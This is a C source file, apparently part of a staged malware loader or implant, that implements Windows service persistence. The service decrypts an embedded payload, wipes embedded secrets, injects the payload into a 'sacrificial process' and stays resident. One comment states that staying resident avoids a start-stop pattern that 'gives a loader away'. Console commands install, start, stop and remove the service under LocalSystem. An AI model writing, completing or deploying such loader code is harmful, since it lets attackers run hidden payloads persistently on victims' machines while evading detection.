/*
 * loader_service.c — Windows SCM service lifecycle and console service
 * install/uninstall/start/stop commands.
 */

#include "loader_internal.h"

#ifndef STAGED_LOADER_NO_SERVICE
static SERVICE_STATUS_HANDLE g_svc_handle = NULL;
#endif

/* --------------------------------------------------------------- service */

#ifndef STAGED_LOADER_NO_SERVICE

static void report_status(DWORD state, DWORD exit_code, DWORD checkpoint,
                          DWORD wait_hint) {
  SERVICE_STATUS ss;

  if (g_svc_handle == NULL) {
    return;
  }
  memset(&ss, 0, sizeof(ss));
  ss.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
  ss.dwCurrentState = state;
  ss.dwControlsAccepted = (state == SERVICE_RUNNING)
                              ? (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN)
                              : 0;
  ss.dwWin32ExitCode = exit_code;
  ss.dwCheckPoint = checkpoint;
  ss.dwWaitHint = wait_hint;
  SetServiceStatus(g_svc_handle, &ss);
}

static DWORD WINAPI ctrl_handler(DWORD ctrl, DWORD evt_type, void *evt_data,
                                 void *ctx) {
  (void)evt_type;
  (void)evt_data;
  (void)ctx;

  switch (ctrl) {
  case SERVICE_CONTROL_STOP:
  case SERVICE_CONTROL_SHUTDOWN:
    report_status(SERVICE_STOP_PENDING, NO_ERROR, 1, 30000);
    /* Kill the sacrificial process and let do_inject's poll loop notice the
     * stop event / dead child and perform its own handle cleanup. We never
     * close the shared handle here (do_inject owns it) to avoid a
     * double-close race; a redundant TerminateProcess is harmless. */
#ifndef SELF_LOAD
    if (g_child != NULL) {
      TerminateProcess(g_child, 1);
    }
#endif
    SetEvent(g_stop_event);
    return NO_ERROR;
  case SERVICE_CONTROL_INTERROGATE:
    return NO_ERROR;
  default:
    return ERROR_CALL_NOT_IMPLEMENTED;
  }
}

VOID WINAPI service_main(DWORD argc, LPWSTR *argv) {
  unsigned char *payload = NULL;
  size_t payload_len = 0;
  DWORD err;

  (void)argc;
  (void)argv;

  g_stop_event = CreateEventW(NULL, TRUE, FALSE, NULL);
  g_svc_handle =
      RegisterServiceCtrlHandlerExW(g_service_name, ctrl_handler, NULL);
  if (g_svc_handle == NULL) {
    LOG(L"RegisterServiceCtrlHandlerExW failed: %lu", GetLastError());
    return;
  }

  report_status(SERVICE_START_PENDING, NO_ERROR, 1, 10000);

  if (decrypt_payload(&payload, &payload_len) != 0) {
    wipe_embedded_secrets();
    err = ERROR_RESOURCE_DATA_NOT_FOUND;
  } else {
    wipe_embedded_secrets();
    report_status(SERVICE_RUNNING, NO_ERROR, 0, 0);
#ifdef SELF_LOAD
    err = self_load(payload, payload_len) == 0 ? NO_ERROR : ERROR_GEN_FAILURE;
    free_payload(payload, payload_len);
#else
    err = do_inject(payload, payload_len);
    free_payload(payload, payload_len);
    /* Normal service lifecycle: after a successful injection stay resident
     * and wait for the SCM to stop us. The agent already runs in the
     * sacrificial process, so idling here costs nothing and avoids the
     * one-shot START_PENDING -> RUNNING -> STOPPED pattern that gives a
     * loader away. A stop that arrives during injection is reported as a
     * clean stop by verify_child (ERROR_CANCELLED). */
    if (err == ERROR_CANCELLED) {
      err = NO_ERROR;
    } else if (err == NO_ERROR && g_stop_event != NULL) {
      WaitForSingleObject(g_stop_event, INFINITE);
    }
#endif
  }

  report_status(SERVICE_STOPPED, err, 0, 0);
  if (g_stop_event != NULL) {
    CloseHandle(g_stop_event);
    g_stop_event = NULL;
  }
}

/* ------------------------------------------------------------- install CLI */

/* close_service_handles releases either handle if it was opened; keeps the
 * early-return paths below free of duplicated cleanup. */
static void close_service_handles(SC_HANDLE scm, SC_HANDLE svc) {
  if (svc != NULL) {
    CloseServiceHandle(svc);
  }
  if (scm != NULL) {
    CloseServiceHandle(scm);
  }
}

int service_install(void) {
  SC_HANDLE scm;
  SC_HANDLE svc;
  wchar_t image[MAX_PATH];

  if (GetModuleFileNameW(NULL, image, MAX_PATH) == 0) {
    LOG(L"GetModuleFileNameW failed: %lu", GetLastError());
    return 1;
  }

  scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
  if (scm == NULL) {
    LOG(L"OpenSCManagerW failed (need admin?): %lu", GetLastError());
    return 1;
  }
  svc =
      CreateServiceW(scm, g_service_name, g_service_name, SERVICE_ALL_ACCESS,
                     SERVICE_WIN32_OWN_PROCESS, SERVICE_DEMAND_START,
                     SERVICE_ERROR_NORMAL, image, NULL, NULL, NULL, NULL, NULL);
  if (svc == NULL) {
    LOG(L"CreateServiceW failed: %lu", GetLastError());
    close_service_handles(scm, svc);
    return 1;
  }
  LOG(L"service '%s' installed (%s)", g_service_name, image);
#ifdef DEBUG
  wprint(L"start it with: sc start %s\n", g_service_name);
#endif
  close_service_handles(scm, svc);
  return 0;
}

int service_uninstall(void) {
  SC_HANDLE scm;
  SC_HANDLE svc;
  SERVICE_STATUS ss;
  int i;

  scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
  if (scm == NULL) {
    LOG(L"OpenSCManagerW failed (need admin?): %lu", GetLastError());
    return 1;
  }
  svc = OpenServiceW(scm, g_service_name, SERVICE_ALL_ACCESS);
  if (svc == NULL) {
    LOG(L"OpenServiceW failed: %lu", GetLastError());
    close_service_handles(scm, svc);
    return 1;
  }
  if (ControlService(svc, SERVICE_CONTROL_STOP, &ss)) {
    LOG(L"service stopped");
    /* Wait (up to 10 s) for the service to actually stop before deleting it;
     * DeleteService fails while the service is still running. */
    for (i = 0; i < 100; i++) {
      if (!QueryServiceStatus(svc, &ss)) {
        break;
      }
      if (ss.dwCurrentState == SERVICE_STOPPED) {
        break;
      }
      Sleep(100);
    }
  }
  if (!DeleteService(svc)) {
    LOG(L"DeleteService failed: %lu", GetLastError());
    close_service_handles(scm, svc);
    return 1;
  }
  LOG(L"service '%s' removed", g_service_name);
  close_service_handles(scm, svc);
  return 0;
}

int service_start_stop(int start) {
  SC_HANDLE scm;
  SC_HANDLE svc;
  SERVICE_STATUS ss;

  scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
  if (scm == NULL) {
    LOG(L"OpenSCManagerW failed: %lu", GetLastError());
    return 1;
  }
  svc = OpenServiceW(scm, g_service_name, SERVICE_START | SERVICE_STOP);
  if (svc == NULL) {
    LOG(L"OpenServiceW failed: %lu", GetLastError());
    close_service_handles(scm, svc);
    return 1;
  }
  if (start) {
    if (!StartServiceW(svc, 0, NULL)) {
      LOG(L"StartServiceW failed: %lu", GetLastError());
      close_service_handles(scm, svc);
      return 1;
    }
    LOG(L"service '%s' started", g_service_name);
  } else {
    if (!ControlService(svc, SERVICE_CONTROL_STOP, &ss)) {
      LOG(L"ControlService failed: %lu", GetLastError());
      close_service_handles(scm, svc);
      return 1;
    }
    LOG(L"service '%s' stop requested", g_service_name);
  }
  close_service_handles(scm, svc);
  return 0;
}

#endif /* STAGED_LOADER_NO_SERVICE */

void print_usage(void) {
#ifdef DEBUG
#ifndef STAGED_LOADER_NO_SERVICE
  /* Long-form help for debug/lab builds only. */
  wprint(L"usage (service: %s)\n"
         L"\n"
         L"When started by the Service Control Manager this service runs the\n"
         L"embedded payload in %s and then stays resident until stopped.\n"
         L"\n"
         L"Console commands:\n"
         L"  --install      register '%s' (LocalSystem, demand start)\n"
         L"  --uninstall    remove '%s'\n"
         L"  --start        start '%s'\n"
         L"  --stop         stop '%s'\n"
         L"  --run          run once in the foreground (debugging)\n"
         L"  --help         this help\n",
         g_service_name, SACRIFICIAL_PROCESS, g_service_name, g_service_name,
         g_service_name, g_service_name);
#else
  wprint(L"usage: %s [--run]\n", g_service_name);
#endif
#else
  (void)0;
#endif
}
